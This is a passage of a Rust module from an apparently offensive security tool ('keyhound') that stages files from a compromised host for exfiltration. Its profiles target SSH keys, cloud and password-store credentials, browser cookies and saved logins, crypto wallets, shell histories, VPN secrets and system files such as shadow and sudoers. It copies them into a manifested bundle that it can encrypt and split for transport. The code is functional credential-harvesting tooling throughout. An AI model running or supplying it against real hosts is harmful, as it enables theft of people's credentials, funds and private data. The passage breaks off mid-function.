//! Operator-oriented collection: stage the high-value files a red teamer would
//! pull off a compromised host into a reproducible, hash-manifested bundle.
//!
//! This module deliberately stops at *collection and packaging*. It opens no
//! network sockets, installs nothing, and never modifies the source tree. Moving
//! the bundle off the host is left to the operator's transport of choice.

use anyhow::{bail, Context, Result};
use globset::{Glob, GlobSet, GlobSetBuilder};
use ignore::WalkBuilder;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeSet, HashMap, HashSet};
use std::fs;
use std::io::{Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};

use crate::model::Severity;
use crate::rules::RuleEngine;
use crate::scanner::{scan_path, ScanConfig};

/// A collection profile. Profiles are additive and intentionally path-based:
/// a red teamer wants the browser cookie database even when no regex calls it a
/// "secret", and wants the scanner's rule hits even when the path looks boring.
#[derive(
    Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize, clap::ValueEnum,
)]
#[serde(rename_all = "kebab-case")]
pub enum ExfilProfile {
    /// SSH keys, cloud credentials, password stores, VPN configs, tokens.
    Creds,
    /// Browser logins, cookies, local state and history databases.
    Browser,
    /// Cloud and SaaS credential directories.
    Cloud,
    /// Developer credential files, `.env`, certificates and IaC state.
    Dev,
    /// Shell, database and REPL histories.
    History,
    /// VPN, WireGuard, Tailscale, ZeroTier and network-manager profiles.
    Vpn,
    /// Crypto wallets and keystores.
    Wallet,
    /// System account, SSH daemon, sudo, cron and auth-log files.
    System,
    /// Documents, desktop, downloads and notes (large; opt in).
    Docs,
    /// Every profile above.
    All,
}

impl ExfilProfile {
    pub fn as_str(self) -> &'static str {
        match self {
            ExfilProfile::Creds => "creds",
            ExfilProfile::Browser => "browser",
            ExfilProfile::Cloud => "cloud",
            ExfilProfile::Dev => "dev",
            ExfilProfile::History => "history",
            ExfilProfile::Vpn => "vpn",
            ExfilProfile::Wallet => "wallet",
            ExfilProfile::System => "system",
            ExfilProfile::Docs => "docs",
            ExfilProfile::All => "all",
        }
    }

    fn expanded(self) -> &'static [ExfilProfile] {
        const ALL: &[ExfilProfile] = &[
            ExfilProfile::Creds,
            ExfilProfile::Browser,
            ExfilProfile::Cloud,
            ExfilProfile::Dev,
            ExfilProfile::History,
            ExfilProfile::Vpn,
            ExfilProfile::Wallet,
            ExfilProfile::System,
            ExfilProfile::Docs,
        ];
        match self {
            ExfilProfile::All => ALL,
            other => match other {
                ExfilProfile::Creds => &[ExfilProfile::Creds],
                ExfilProfile::Browser => &[ExfilProfile::Browser],
                ExfilProfile::Cloud => &[ExfilProfile::Cloud],
                ExfilProfile::Dev => &[ExfilProfile::Dev],
                ExfilProfile::History => &[ExfilProfile::History],
                ExfilProfile::Vpn => &[ExfilProfile::Vpn],
                ExfilProfile::Wallet => &[ExfilProfile::Wallet],
                ExfilProfile::System => &[ExfilProfile::System],
                ExfilProfile::Docs => &[ExfilProfile::Docs],
                ExfilProfile::All => unreachable!(),
            },
        }
    }

    /// Whether this path belongs to the profile. Matching is component-aware and
    /// case-insensitive so it behaves the same on macOS, Linux and Windows.
    pub fn matches_path(self, path: &Path) -> bool {
        self.expanded().iter().any(|p| p.matches_one(path))
    }

    fn matches_one(self, path: &Path) -> bool {
        let p = normalize(path);
        let base = basename(&p);
        match self {
            ExfilProfile::Creds => is_creds(&p, &base),
            ExfilProfile::Browser => is_browser(&p, &base),
            ExfilProfile::Cloud => is_cloud(&p, &base),
            ExfilProfile::Dev => is_dev(&p, &base),
            ExfilProfile::History => is_history(&p, &base),
            ExfilProfile::Vpn => is_vpn(&p, &base),
            ExfilProfile::Wallet => is_wallet(&p, &base),
            ExfilProfile::System => is_system(&p, &base),
            ExfilProfile::Docs => is_docs(&p, &base),
            ExfilProfile::All => unreachable!("All is expanded before matching"),
        }
    }
}

fn normalize(path: &Path) -> String {
    path.to_string_lossy()
        .replace('\\', "/")
        .to_ascii_lowercase()
}

fn basename(path: &str) -> String {
    path.rsplit('/').next().unwrap_or(path).to_string()
}

/// True when `needle` appears as a complete path segment sequence.
fn has_dir(path: &str, needle: &str) -> bool {
    let needle = needle.trim_matches('/').to_ascii_lowercase();
    path == needle
        || path.starts_with(&format!("{needle}/"))
        || path.ends_with(&format!("/{needle}"))
        || path.contains(&format!("/{needle}/"))
}

fn has_component(path: &str, name: &str) -> bool {
    path.split('/').any(|c| c.eq_ignore_ascii_case(name))
}

fn base_eq(base: &str, names: &[&str]) -> bool {
    names.iter().any(|n| base.eq_ignore_ascii_case(n))
}

fn base_starts(base: &str, prefixes: &[&str]) -> bool {
    prefixes.iter().any(|p| base.starts_with(p))
}

fn base_ends(base: &str, suffixes: &[&str]) -> bool {
    suffixes.iter().any(|s| base.ends_with(s))
}

fn is_creds(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        ".ssh",
        ".aws",
        ".azure",
        ".gcloud",
        ".kube",
        ".docker",
        ".gnupg",
        ".password-store",
        ".terraform.d",
        ".config/gh",
        ".config/git",
        ".config/heroku",
        ".config/doppler",
        ".config/1password",
        ".config/op",
        ".config/bitwarden",
        ".config/keepass",
        ".config/sops",
        ".config/age",
        ".config/rclone",
        ".config/pulumi",
        ".config/vault",
        ".config/signal",
        ".local/share/keyrings",
        "library/keychains",
        "appdata/roaming/gnupg",
        "appdata/roaming/keepass",
    ];
    if DIRS.iter().any(|d| has_dir(path, d)) {
        return true;
    }
    base_eq(
        base,
        &[
            ".git-credentials",
            ".netrc",
            "_netrc",
            ".npmrc",
            ".pypirc",
            ".htpasswd",
            ".pgpass",
            ".my.cnf",
            ".dockercfg",
            "credentials",
            "credentials.json",
            "service-account.json",
            "authorized_keys",
            "known_hosts",
            "login.keychain-db",
            "keychain-db",
            "secring.gpg",
            "pubring.gpg",
            "wallet.dat",
        ],
    ) || base_starts(
        base,
        &[
            "id_rsa",
            "id_ed25519",
            "id_ecdsa",
            "id_dsa",
            "service-account",
        ],
    ) || base_ends(
        base,
        &[
            ".pem",
            ".key",
            ".ppk",
            ".p12",
            ".pfx",
            ".jks",
            ".keystore",
            ".kdbx",
            ".ovpn",
            ".mobileconfig",
            ".rdp",
        ],
    )
}

fn is_cloud(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        ".aws",
        ".azure",
        ".gcloud",
        ".kube",
        ".oci",
        ".aliyun",
        ".config/gh",
        ".config/heroku",
        ".config/doppler",
        ".config/rclone",
        ".config/terraform",
        ".config/pulumi",
        ".config/databricks",
        ".config/vault",
        ".config/consul",
        ".config/nomad",
        ".config/linode-cli",
        ".config/digitalocean",
        ".config/wrangler",
        ".config/cloudflare",
        ".config/vercel",
        ".config/netlify",
        ".config/supabase",
        ".terraform.d",
        ".fly",
        ".supabase",
        "appdata/roaming/gcloud",
        "library/application support/gcloud",
    ];
    DIRS.iter().any(|d| has_dir(path, d))
        || base_eq(
            base,
            &[
                ".vault-token",
                "credentials",
                "credentials.json",
                "application_default_credentials.json",
                "access_tokens.db",
                "service-account.json",
            ],
        )
        || base_starts(base, &["service-account"])
}

fn is_browser(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        ".mozilla/firefox",
        ".config/google-chrome",
        ".config/chromium",
        ".config/bravesoftware",
        ".config/microsoft-edge",
        ".config/vivaldi",
        ".config/opera",
        "library/application support/google/chrome",
        "library/application support/firefox",
        "library/application support/bravesoftware",
        "library/application support/microsoft edge",
        "library/application support/vivaldi",
        "library/safari",
        "library/cookies",
        "appdata/local/google/chrome",
        "appdata/local/microsoft/edge",
        "appdata/roaming/mozilla/firefox",
        "appdata/roaming/opera software",
    ];
    if DIRS.iter().any(|d| has_dir(path, d)) {
        return true;
    }
    base_eq(
        base,
        &[
            "login data",
            "login data for account",
            "cookies",
            "local state",
            "key4.db",
            "logins.json",
            "places.sqlite",
            "history",
            "web data",
            "bookmarks",
            "formhistory.sqlite",
            "cookies.sqlite",
            "permissions.sqlite",
            "signons.sqlite",
            "sessionstore.jsonlz4",
        ],
    )
}

fn is_dev(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        ".m2",
        ".gradle",
        ".cargo",
        ".composer",
        ".config/pip",
        ".config/poetry",
        ".config/uv",
        ".config/hub",
        ".config/glab-cli",
        ".config/sentry",
        ".config/vercel",
        ".config/netlify",
        ".config/fly",
        ".config/wrangler",
        ".config/supabase",
    ];
    if DIRS.iter().any(|d| has_dir(path, d)) {
        return true;
    }
    base_eq(
        base,
        &[
            ".env",
            ".npmrc",
            ".pypirc",
            "credentials",
            "pip.conf",
            "settings.xml",
            "gradle.properties",
            "local.properties",
            "auth.json",
            "docker-compose.yml",
            "docker-compose.yaml",
            "compose.yml",
            "compose.yaml",
        ],
    ) || base.starts_with(".env.")
        || base.ends_with(".env")
        || base_ends(base, &[".tfstate", ".tfvars", ".jks", ".p12", ".pfx"])
}

fn is_history(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[".zsh_sessions", ".local/share/fish"];
    DIRS.iter().any(|d| has_dir(path, d))
        || base_eq(
            base,
            &[
                ".bash_history",
                ".zsh_history",
                ".sh_history",
                ".history",
                ".python_history",
                ".psql_history",
                ".mysql_history",
                ".sqlite_history",
                ".irb_history",
                ".node_repl_history",
                ".lesshst",
                ".viminfo",
                "consolehost_history.txt",
            ],
        )
        || base_starts(base, &["powershell_transcript"])
}

fn is_vpn(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        "wireguard",
        "tailscale",
        "zerotier",
        "openvpn",
        "strongswan",
        "ipsec.d",
        "networkmanager/system-connections",
        "library/preferences/com.apple.networkextension",
    ];
    DIRS.iter().any(|d| has_dir(path, d))
        || base_eq(
            base,
            &[
                "ipsec.secrets",
                "ipsec.conf",
                "wg0.conf",
                "tailscaled.state",
                "identity.state",
            ],
        )
        || base_ends(base, &[".ovpn", ".mobileconfig", ".wg", ".conf"])
            && has_component(path, "vpn")
}

fn is_wallet(path: &str, base: &str) -> bool {
    const DIRS: &[&str] = &[
        ".bitcoin",
        ".ethereum",
        ".electrum",
        ".monero",
        ".litecoin",
        ".dogecoin",
        ".config/electrum",
        ".config/exodus",
        ".walletwasabi",
        ".sparrow",
        ".config/solana",
        ".config/phantom",
        "nkbihfbeogaeaoehlefnkodbefgpgknn",
        "library/application support/exodus",
        "library/application support/electrum",
        "appdata/roaming/exodus",
        "appdata/roaming/electrum",
    ];
    DIRS.iter().any(|d| has_dir(path, d))
        || base_eq(base, &["wallet.dat", "wallet.json"])
        || base_starts(base, &["utc--", "monero-wallet-"])
        || base.ends_with(".wallet")
}

fn is_system(path: &str, base: &str) -> bool {
    const PREFIXES: &[&str] = &[
        "/etc/ssh",
        "/etc/kubernetes",
        "/etc/sudoers",
        "/etc/cron",
        "/var/spool/cron",
        "/var/lib/kubelet",
        "/var/log/auth.log",
        "/var/log/secure",
        "/var/log/sudo.log",
        "/root/",
        "/private/etc/ssh",
        "/private/etc/kubernetes",
        "/private/etc/sudoers",
        "/private/var/root/",
        "/library/keychains",
    ];
    PREFIXES.iter().any(|p| path.starts_with(p))
        || base_eq(
            base,
            &[
                "passwd",
                "shadow",
                "gshadow",
                "sudoers",
                "hosts",
                "hostname",
                "resolv.conf",
                "fstab",
                "crontab",
            ],
        ) && (has_component(path, "etc") || has_component(path, "private"))
}

fn is_docs(path: &str, _base: &str) -> bool {
    const DIRS: &[&str] = &[
        "documents",
        "desktop",
        "downloads",
        "notes",
        "obsidian",
        "dropbox",
        "google drive",
        "onedrive",
        "icloud drive",
    ];
    DIRS.iter().any(|d| has_dir(path, d))
}

/// Extra manifest renderings written next to the canonical `manifest.json`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, clap::ValueEnum)]
pub enum ManifestFormat {
    Json,
    Jsonl,
    Csv,
}

impl ManifestFormat {
    pub fn extension(self) -> &'static str {
        match self {
            ManifestFormat::Json => "json",
            ManifestFormat::Jsonl => "jsonl",
            ManifestFormat::Csv => "csv",
        }
    }
}

/// Options for [`collect_exfil`].
#[derive(Debug, Clone)]
pub struct ExfilOptions {
    pub targets: Vec<PathBuf>,
    pub output: PathBuf,
    pub profiles: Vec<ExfilProfile>,
    /// Extra glob patterns to include even when no profile matches.
    pub include: Vec<String>,
    /// Glob patterns to exclude.
    pub exclude: Vec<String>,
    pub max_file_size: u64,
    pub max_total_size: u64,
    /// Run the secret scanner over each collected file to enrich the manifest.
    pub scan: bool,
    /// Package the staging directory as a `.tar.gz`.
    pub archive: bool,
    /// Split the archive into chunks of this many bytes.
    pub split: Option<u64>,
    /// Encrypt the archive to this GPG recipient before splitting.
    pub gpg_recipient: Option<String>,
    /// Encrypt the archive to this age recipient before splitting.
    pub age_recipient: Option<String>,
    /// Extra manifest renderings (JSON is always written as the canonical copy).
    pub manifest_formats: Vec<ManifestFormat>,
    /// Continue an interrupted collection from an existing manifest.
    pub resume: bool,
    pub dry_run: bool,
    pub keep_staging: bool,
    pub no_prune: bool,
    pub engagement: Option<String>,
}

impl Default for ExfilOptions {
    fn default() -> Self {
        Self {
            targets: vec![PathBuf::from(".")],
            output: PathBuf::from("keyhound-exfil"),
            profiles: vec![ExfilProfile::Creds],
            include: Vec::new(),
            exclude: Vec::new(),
            max_file_size: 32 * 1024 * 1024,
            max_total_size: 2 * 1024 * 1024 * 1024,
            scan: true,
            archive: false,
            split: None,
            gpg_recipient: None,
            age_recipient: None,
            manifest_formats: vec![ManifestFormat::Json],
            resume: false,
            dry_run: false,
            keep_staging: true,
            no_prune: false,
            engagement: None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HostInfo {
    pub hostname: String,
    pub username: String,
    pub platform: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExfilLimits {
    pub max_file_size: u64,
    pub max_total_size: u64,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ExfilStats {
    pub files_seen: usize,
    pub files_skipped: usize,
    pub collected: usize,
    pub duplicates: usize,
    pub bytes_collected: u64,
    pub findings_total: usize,
    /// The total-size cap stopped collection early.
    pub truncated: bool,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ExfilFindings {
    pub count: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub max_severity: Option<Severity>,
    pub rule_ids: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExfilItem {
    pub source_path: String,
    pub bundle_path: String,
    pub sha256: String,
    pub size: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub modified_unix: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub mode: Option<u32>,
    pub profiles: Vec<String>,
    pub findings: ExfilFindings,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub also_at: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExfilManifest {
    pub tool: String,
    pub version: String,
    pub created_unix: u64,
    pub created_at: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub engagement: Option<String>,
    pub host: HostInfo,
    pub targets: Vec<String>,
    pub profiles: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub encryption: Option<String>,
    pub limits: ExfilLimits,
    pub stats: ExfilStats,
    pub items: Vec<ExfilItem>,
}

#[derive(Debug, Clone)]
pub struct ExfilResult {
    pub manifest: ExfilManifest,
    /// The canonical JSON manifest (also the first entry of `manifest_paths`).
    pub manifest_path: PathBuf,
    pub manifest_paths: Vec<PathBuf>,
    pub staging_dir: PathBuf,
    pub archive_path: Option<PathBuf>,
    pub chunks: Vec<PathBuf>,
}

fn globset(patterns: &[String]) -> Result<GlobSet> {
    let mut builder = GlobSetBuilder::new();
    for p in patterns {
        builder.add(Glob::new(p).with_context(|| format!("invalid glob pattern '{p}'"))?);
    }
    builder.build().context("failed to build glob set")
}

fn match_any(set: &GlobSet, path: &Path, rel: &Path) -> bool {
    set.is_match(path) || set.is_match(rel)
}

fn is_within(path: &Path, parent: &Path) -> bool {
    let p = path.canonicalize().unwrap_or_else(|_| path.to_path_buf());
    let q = parent
        .canonicalize()
        .unwrap_or_else(|_| parent.to_path_buf());
    p.starts_with(&q)
}

fn hash_file(path: &Path) -> Result<(String, u64)> {
    let mut file =
        fs::File::open(path).with_context(|| format!("failed to open {}", path.display()))?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 128 * 1024];
    let mut total = 0u64;
    loop {
        let n = file
            .read(&mut buf)
            .with_context(|| format!("failed to read {}", path.display()))?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
        total += n as u64;
    }
    Ok((format!("{:x}", hasher.finalize()), total))
}

fn unix_meta(meta: &fs::Metadata) -> (Option<u64>, Option<u32>) {
    let modified = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_secs());
    #[cfg(unix)]
    let mode = {
        use std::os::unix::fs::PermissionsExt;
        Some(meta.permissions().mode() & 0o7777)
    };
    #[cfg(not(unix))]
    let mode = None;
    (modified, mode)
}

fn safe_relative(root: &Path, path: &Path) -> PathBuf {
    let rel = path.strip_prefix(root).unwrap_or(path);
    let mut out = PathBuf::new();
    for comp in rel.components() {
        match comp {
            Component::Normal(c) => out.push(c),
            Component::CurDir => {}
            // A bundle path must never escape its own root.
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {}
        }
    }
    if out.as_os_str().is_empty() {
        out.push(path.file_name().unwrap_or_default());
    }
    out
}

fn root_label(target: &Path, index: usize, used: &mut HashSet<String>) -> String {
    let base = if target.is_file() {
        target
            .parent()
            .and_then(Path::file_name)
            .or_else(|| target.file_name())
    } else {
        target.file_name()
    }
    .map(|s| s.to_string_lossy().into_owned())
    .filter(|s| !s.is_empty())
    .unwrap_or_else(|| "root".into());
    let mut label = base.clone();
    let mut n = index + 1;
    while !used.insert(label.clone()) {
        label = format!("{base}-{n}");
        n += 1;
    }
    label
}

fn host_info() -> HostInfo {
    let hostname = std::env::var("HOSTNAME")
        .ok()
        .filter(|s| !s.is_empty())
        .or_else(|| {
            fs::read_to_string("/etc/hostname")
                .ok()
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
        })
        .unwrap_or_else(|| "unknown".into());
    let username = std::env::var("USER")
        .or_else(|_| std::env::var("USERNAME"))
        .unwrap_or_else(|_| "unknown".into());
    HostInfo {
        hostname,
        username,
        platform: std::env::consts::OS.to_string(),
    }
}

fn now_unix() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

/// Convert Unix seconds to `YYYY-MM-DDTHH:MM:SSZ` without a date dependency.
fn rfc3339(secs: u64) -> String {
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let (h, min, s) = (rem / 3600, (rem % 3600) / 60, rem % 60);

    // Howard Hinnant's civil_from_days.
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = mp + if mp < 10 { 3 } else { -9 };
    let y = y + i64::from(m <= 2);
    format!("{y:04}-{m:02}-{d:02}T{h:02}:{min:02}:{s:02}Z")
}

fn write_bytes(path: &Path, bytes: &[u8], private: bool) -> Result<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)
            .with_context(|| format!("failed to create {}", parent.display()))?;
    }
    let mut opts = fs::OpenOptions::new();
    opts.write(true).create(true).truncate(true);
    #[cfg(unix)]
    if private {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut f = opts
        .open(path)
        .with_context(|| format!("failed to create {}", path.display()))?;
    f.write_all(bytes)
        .with_context(|| format!("failed to write {}", path.display()))?;
    #[cfg(unix)]
    if private {
        use std::os::unix::fs::PermissionsExt;
        f.set_permissions(fs::Permissions::from_mode(0o600))?;
    }
    Ok(())
}

/// Collect matching files into `opts.output`, write a manifest, and optionally
/// package/split the result.
pub fn collect_exfil(
    opts: &ExfilOptions,
    engine: Option<&RuleEngine>,
    scan_cfg: Option<&ScanConfig>,
) -> Result<ExfilResult> {
    if opts.targets.is_empty() {
        bail!("no exfil target specified");
    }
    for t in &opts.targets {
        if !t.exists() {
            bail!("target path does not exist: {}", t.display());
        }
    }
    if opts.gpg_recipient.is_some() && opts.age_recipient.is_some() {
        bail!("choose one encryption recipient: --gpg-recipient or --age-recipient");
    }
    if (opts.gpg_recipient.is_some() || opts.age_recipient.is_some() || opts.split.is_some())
        && !opts.archive
    {
        bail!("--gpg-recipient, --age-recipient and --split require --archive");
    }
    let output = opts.output.clone();
    if output.exists() && !output.is_dir() {
        bail!("output {} exists and is not a directory", output.display());
    }
    let resumed: Option<ExfilManifest> = if opts.resume {
        let path = output.join("staging").join("manifest.json");
        let bytes = fs::read(&path).with_context(|| {
            format!("--resume needs an existing manifest at {}", path.display())
        })?;
        Some(
            serde_json::from_slice(&bytes)
                .with_context(|| format!("failed to parse {}", path.display()))?,
        )
    } else {
        None
    };
    if resumed.is_none()
        && output.is_dir()
        && fs::read_dir(&output)
            .map(|mut d| d.next().is_some())
            .unwrap_or(false)
    {
        bail!(
            "output {} is not empty; remove it, choose another --output, or pass --resume",
            output.display()
        );
    }

    let include = globset(&opts.include)?;
    let exclude = globset(&opts.exclude)?;
    let profiles: BTreeSet<ExfilProfile> = if opts.profiles.is_empty() {
        [ExfilProfile::Creds].into_iter().collect()
    } else {
        opts.profiles.iter().copied().collect()
    };

    let staging = output.join("staging");
    let files_root = staging.join("files");
    if !opts.dry_run {
        fs::create_dir_all(&files_root)
            .with_context(|| format!("failed to create {}", files_root.display()))?;
    }

    let mut used_labels = HashSet::new();
    let roots: Vec<(PathBuf, String)> = opts
        .targets
        .iter()
        .enumerate()
        .map(|(i, t)| (t.clone(), root_label(t, i, &mut used_labels)))
        .collect();

    let created = now_unix();
    let targets: Vec<String> = opts
        .targets
        .iter()
        .map(|p| p.display().to_string())
        .collect();
    let profile_names: Vec<String> = profiles.iter().map(|p| p.as_str().to_string()).collect();
    let limits = ExfilLimits {
        max_file_size: opts.max_file_size,
        max_total_size: opts.max_total_size,
    };
    let encryption = opts
        .gpg_recipient
        .as_ref()
        .map(|r| format!("gpg:{r}"))
        .or_else(|| opts.age_recipient.as_ref().map(|r| format!("age:{r}")));
    let mut manifest = match resumed {
        Some(mut m) => {
            m.engagement = opts.engagement.clone().or(m.engagement);
            m.targets = targets;
            m.profiles = profile_names;
            m.limits = limits;
            if encryption.is_some() {
                m.encryption = encryption.clone();
            }
            m
        }
        None => ExfilManifest {
            tool: "keyhound".into(),
            version: env!("CARGO_PKG_VERSION").into(),
            created_unix: created,
            created_at: rfc3339(created),
            engagement: opts.engagement.clone(),
            host: host_info(),
            targets,
            profiles: profile_names,
            encryption,
            limits,
            stats: ExfilStats::default(),
            items: Vec::new(),
        },
    };

    let mut by_hash: HashMap<String, usize> = manifest
        .items
        .iter()
        .enumerate()
        .map(|(i, item)| (item.sha256.clone(), i))
        .collect();
    let mut total = manifest.stats.bytes_collected;
    let mut truncated = false;

    'targets: for (walk_root, label) in &roots {
        let mut builder = WalkBuilder::new(walk_root);
        builder
            .hidden(false)
            .ignore(false)
            .git_ignore(false)
            .git_global(false)
            .git_exclude(false)
            .follow_links(false);
        let output_for_filter = output.clone();
        let no_prune = opts.no_prune;
        builder.filter_entry(move |entry| {
            let Some(ft) = entry.file_type() else {
                return true;
            };
            if !ft.is_dir() {
                return true;
            }
            let p = entry.path();
            if is_within(p, &output_for_filter) {
                return false;
            }
            if no_prune {
                return true;
            }
            let name = entry.file_name().to_string_lossy();
            // Keep the small, high-value .git metadata (config, hooks, refs);
            // skip only object and LFS bulk.
            if name == ".git" {
                return true;
            }
            if p.parent().is_some_and(|parent| {
                parent.ends_with(".git") && matches!(name.as_ref(), "objects" | "lfs" | "modules")
            }) {
                return false;
            }
            if matches!(
                name.as_ref(),
                "node_modules" | "target" | "vendor" | "dist" | "build" | ".cache" | "Caches"
            ) {
                return false;
            }
            // Never descend into virtual filesystems when someone points this at /.
            if matches!(name.as_ref(), "proc" | "sys" | "dev" | "run")
                && p.parent().is_some_and(|parent| parent == Path::new("/"))
            {
                return false;
            }
            true
        });

        for entry in builder.build() {
            let entry = match entry {
                Ok(e) => e,
                Err(_) => {
                    manifest.stats.files_skipped += 1;
                    continue;
                }
            };
            if !entry.file_type().is_some_and(|ft| ft.is_file()) {
                continue;
            }
            let path = entry.path();
            manifest.stats.files_seen += 1;
            let rel = safe_relative(walk_root, path);
            if !exclude.is_empty() && match_any(&exclude, path, &rel) {
                manifest.stats.files_skipped += 1;
                continue;
            }
            let mut matched: Vec<ExfilProfile> = profiles
                .iter()
                .copied()
                .filter(|p| p.matches_path(path))
                .collect();
            if !include.is_empty() && match_any(&include, path, &rel) {
                matched.push(ExfilProfile::Creds);
            }
            matched.sort();
            matched.dedup();
            if matched.is_empty() {
                manifest.stats.files_skipped += 1;
                continue;
            }
            let meta = match fs::metadata(path) {
                Ok(m) => m,
                Err(_) => {
                    manifest.stats.files_skipped += 1;
                    continue;
                }
            };
            if meta.len() == 0 || meta.len() > opts.max_file_size {
                manifest.stats.files_skipped += 1;
                continue;
            }
            if total.saturating_add(meta.len()) > opts.max_total_size {
                truncated = true;
                break 'targets;
            }

            let (sha, size) = hash_file(path)?;
            if let Some(&idx) = by_hash.get(&sha) {
                let source = path.display().to_string();
                if !manifest.items[idx].also_at.contains(&source) {
                    manifest.stats.duplicates += 1;
                    manifest.items[idx].also_at.push(source);
                }
                continue;
            }

            let (modified, mode) = unix_meta(&meta);
            let mut findings = ExfilFindings::default();
            if opts.scan {
                if let (Some(engine), Some(cfg)) = (engine, scan_cfg) {
                    if let Ok(report) = scan_path(path, engine, cfg) {
                        findings.count = report.findings.len();
                        findings.max_severity = report.findings.iter().map(|f| f.severity).max();
                        let mut ids: Vec<String> =
                            report.findings.iter().map(|f| f.rule_id.clone()).collect();
                        ids.sort();
                        ids.dedup();
                        findings.rule_ids = ids;
                    }
                }
            }

            let bundle_rel = Path::new("files").join(label).join(&rel);
            let bundle_path = staging.join(&bundle_rel);
            if !opts.dry_run {
                if let Some(parent) = bundle_path.parent() {
                    fs::create_dir_all(parent)?;
                }
                fs::copy(path, &bundle_path).with_context(|| {
                    format!(
                        "failed to copy {} to {}",
                        path.display(),
                        bundle_path.display()
                    )
                })?;
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    fs::set_permissions(&bundle_path, fs::Permissions::from_mode(0o600))?;
                }
            }

            let idx = manifest.items.len();
            by_hash.insert(sha.clone(), idx);
            total += size;
            manifest.stats.findings_total += findings.count;
            manifest.items.push(ExfilItem {
                source_path: path.display().to_string(),
                bundle_path: bundle_rel.to_string_lossy().replace('\\', "/"),
                sha256: sha,
                size,
                modified_unix: modified,
                mode,
                profiles: matched.iter().map(|p| p.as_str().to_string()).collect(),
                findings,
                also_at: Vec::new(),
            });
        }
    }

    manifest.stats.collected = manifest.items.len();
    manifest.stats.bytes_collected = total;
    manifest.stats.truncated = truncated;

    let manifest_path = staging.join("manifest.json");
    if opts.dry_run {
        return Ok(ExfilResult {
            manifest,
            manifest_path: manifest_path.clone(),
            manifest_paths: vec![manifest_path],
            staging_dir: staging,
            archive_path: None,
            chunks: Vec::new(),
        });
    }

    let manifest_paths = write_manifests(&manifest, &staging, &opts.manifest_formats)?;

    let mut archive_path = None;
    let mut chunks = Vec::new();
    if opts.archive {
        let archive = output.join("keyhound-exfil.tar.gz");
        write_tar_gz(&staging, &archive)?;
        let mut transport = archive.clone();
        if let Some(recipient) = &opts.gpg_recipient {
            let encrypted = encrypt_with_gpg(&archive, recipient)?;
            fs::remove_file(&archive).ok();
            transport = encrypted;
        } else if let Some(recipient) = &opts.age_recipient {
            let encrypted = encrypt_with_age(&archive, recipient)?;
            fs::remove_file(&archive).ok();
            transport = encrypted;
        }
        archive_path = Some(transport.clone());
        if let Some(split) = opts.split {
            chunks = split_file(&transport, split, &output)?;
        }
        if !opts.keep_staging {
            fs::remove_dir_all(&staging).with_context(|| {
                format!("failed to remove staging directory {}", staging.display())
            })?;
        }
    }

    Ok(ExfilResult {
        manifest,
        manifest_path: manifest_paths
            .first()
            .cloned()
            .unwrap_or_else(|| staging.join("manifest.json")),
        manifest_paths,
        staging_dir: staging,
        archive_path,
        chunks,
    })
}

/// Writes the canonical JSON manifest plus any requested extra renderings.
fn write_manifests(
    manifest: &ExfilManifest,
    dir: &Path,
    formats: &[ManifestFormat],
) -> Result<Vec<PathBuf>> {
    let mut wanted = formats.to_vec();
    if !wanted.contains(&ManifestFormat::Json) {
        wanted.insert(0, ManifestFormat::Json);
    }
    wanted.dedup();
    let mut paths = Vec::new();
    for format in wanted {
        let path = dir.join(format!("manifest.{}", format.extension()));
        let bytes = match format {
            ManifestFormat::Json => serde_json::to_vec_pretty(manifest)?,
            ManifestFormat::Jsonl => {
                let mut out = Vec::new();
                for item in &manifest.items {
                    serde_json::to_writer(&mut out, item)?;
                    out.push(b'\n');
                }
                out
            }
            ManifestFormat::Csv => manifest_csv(manifest).into_bytes(),
        };
        write_bytes(&path, &bytes, true)?;
        paths.push(path);
    }
    Ok(paths)
}

fn csv_field(value: &str) -> String {
    if value.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", value.replace('"', "\"\""))
    } else {
        value.to_string()
    }
}

fn manifest_csv(manifest: &ExfilManifest) -> String {
    let mut out = String::from(
